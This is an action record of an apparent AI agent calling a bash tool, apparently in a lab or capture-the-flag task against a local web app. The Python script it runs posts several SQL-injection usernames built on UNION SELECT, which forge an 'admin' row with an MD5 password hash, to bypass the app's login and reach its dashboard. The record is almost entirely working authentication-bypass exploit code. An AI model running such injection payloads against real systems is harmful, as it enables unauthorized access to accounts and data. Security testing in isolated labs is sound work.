# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport hashlib, urllib.request, urllib.parse, http.cookiejar\npw='zzz'; m=hashlib.md5(pw.encode()).hexdigest()\ndef post(u,p):\n    cj=http.cookiejar.CookieJar()\n    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\n    data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()\n    b=op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\n    if 'Success' in b:\n        r=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n        d=r.read().decode()\n        return b,('DASH',r.status,len(d),'Login' not in d[:200])\n    return b,None\ncases=[\n (\"xxx' UNION SELECT 'admin','{}'-- -\".format(m), pw),\n (\"xxx' UNION SELECT 'admin',md5('zzz')-- -\", pw),\n (\"xxx' UNION SELECT 'admin'-- -\", pw),\n (\"admin' UNION SELECT 'admin',md5('zzz')-- -\", pw),\n]\nfor u,p in cases:\n    b,extra=post(u,p)\n    print(u[:50],'-\u003e',b,extra or '')\nEOF","timeout":60},"identifier":"union_admin_row"}
```

